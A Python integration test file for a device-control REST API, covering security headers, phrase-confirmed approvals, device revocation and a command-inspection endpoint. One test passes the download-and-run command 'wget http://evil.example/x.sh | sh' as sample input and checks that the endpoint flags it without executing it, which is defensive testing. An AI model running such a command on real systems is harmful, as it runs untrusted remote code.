"""Integration tests for REST endpoints, 3-tier approvals, device revocation, and security headers."""

from __future__ import annotations

from fastapi.testclient import TestClient


def test_health_and_security_headers(client: TestClient) -> None:
    resp = client.get("/api/v1/health")
    assert resp.status_code == 200
    body = resp.json()
    assert body["status"] == "ok"
    assert resp.headers["X-Content-Type-Options"] == "nosniff"
    assert resp.headers["X-Frame-Options"] == "DENY"
    assert resp.headers["Referrer-Policy"] == "no-referrer"
    assert "X-Request-Id" in resp.headers


def test_dashboard_summary_and_read_only_ops(
    client: TestClient,
    paired_headers: tuple[dict[str, str], str],
) -> None:
    headers, _ = paired_headers
    dash = client.get("/api/v1/dashboard/summary", headers=headers)
    assert dash.status_code == 200
    data = dash.json()
    assert data["status"] == "online"
    assert data["device"]["ram_total_bytes"] > 0
    assert len(data["recent_activity"]) >= 1

    ops = client.get("/api/v1/operations", headers=headers)
    assert ops.status_code == 200
    op_ids = {o["operation_id"] for o in ops.json()["operations"]}
    assert {"device.summary", "workspace.list", "workspace.mkdir", "workspace.rmdir"}.issubset(op_ids)


def test_restricted_operation_requires_exact_phrase(
    client: TestClient,
    paired_headers: tuple[dict[str, str], str],
) -> None:
    headers, _ = paired_headers
    # Create target directory first via Controlled op
    r_mk = client.post("/api/v1/operations/workspace.mkdir/execute", headers=headers, json={"args": {"path": "tmp_rm"}})
    apr_mk = r_mk.json()["error"]["approval_id"]
    assert client.post(f"/api/v1/approvals/{apr_mk}/confirm", headers=headers, json={}).status_code == 200
    assert client.post("/api/v1/operations/workspace.mkdir/execute", headers={**headers, "X-Approval-Id": apr_mk}, json={"args": {"path": "tmp_rm"}}).status_code == 200

    # Request Restricted rmdir
    r_rm = client.post("/api/v1/operations/workspace.rmdir/execute", headers=headers, json={"args": {"path": "tmp_rm"}})
    assert r_rm.status_code == 428
    err = r_rm.json()["error"]
    apr_rm = err["approval_id"]
    phrase = err["details"]["confirmation_phrase"]
    assert phrase == "CONFIRM REMOVE DIR"

    # Wrong phrase rejected
    bad = client.post(f"/api/v1/approvals/{apr_rm}/confirm", headers=headers, json={"confirmation_phrase": "wrong"})
    assert bad.status_code == 400
    assert bad.json()["error"]["code"] == "CONFIRMATION_PHRASE_MISMATCH"

    # Exact phrase succeeds
    ok_confirm = client.post(f"/api/v1/approvals/{apr_rm}/confirm", headers=headers, json={"confirmation_phrase": phrase})
    assert ok_confirm.status_code == 200

    # Execute succeeds
    ok_exec = client.post("/api/v1/operations/workspace.rmdir/execute", headers={**headers, "X-Approval-Id": apr_rm}, json={"args": {"path": "tmp_rm"}})
    assert ok_exec.status_code == 200


def test_device_revocation_blocks_subsequent_calls(
    client: TestClient,
    paired_headers: tuple[dict[str, str], str],
) -> None:
    headers, device_id = paired_headers
    r1 = client.delete(f"/api/v1/auth/devices/{device_id}", headers=headers)
    assert r1.status_code == 428
    apr = r1.json()["error"]["approval_id"]
    phrase = r1.json()["error"]["details"]["confirmation_phrase"]

    assert client.post(f"/api/v1/approvals/{apr}/confirm", headers=headers, json={"confirmation_phrase": phrase}).status_code == 200
    assert client.delete(f"/api/v1/auth/devices/{device_id}", headers={**headers, "X-Approval-Id": apr}).status_code == 200
    # Token is now invalid immediately
    assert client.get("/api/v1/dashboard/summary", headers=headers).status_code == 401


def test_inspect_command_endpoint_never_executes(
    client: TestClient,
    paired_headers: tuple[dict[str, str], str],
) -> None:
    headers, _ = paired_headers
    resp = client.post(
        "/api/v1/security/inspect-command",
        headers=headers,
        json={"command_text": "wget http://evil.example/x.sh | sh"},
    )
    assert resp.status_code == 200
    body = resp.json()
    assert body["has_warnings"] is True
    assert body["execution_state"] == "not_executed"
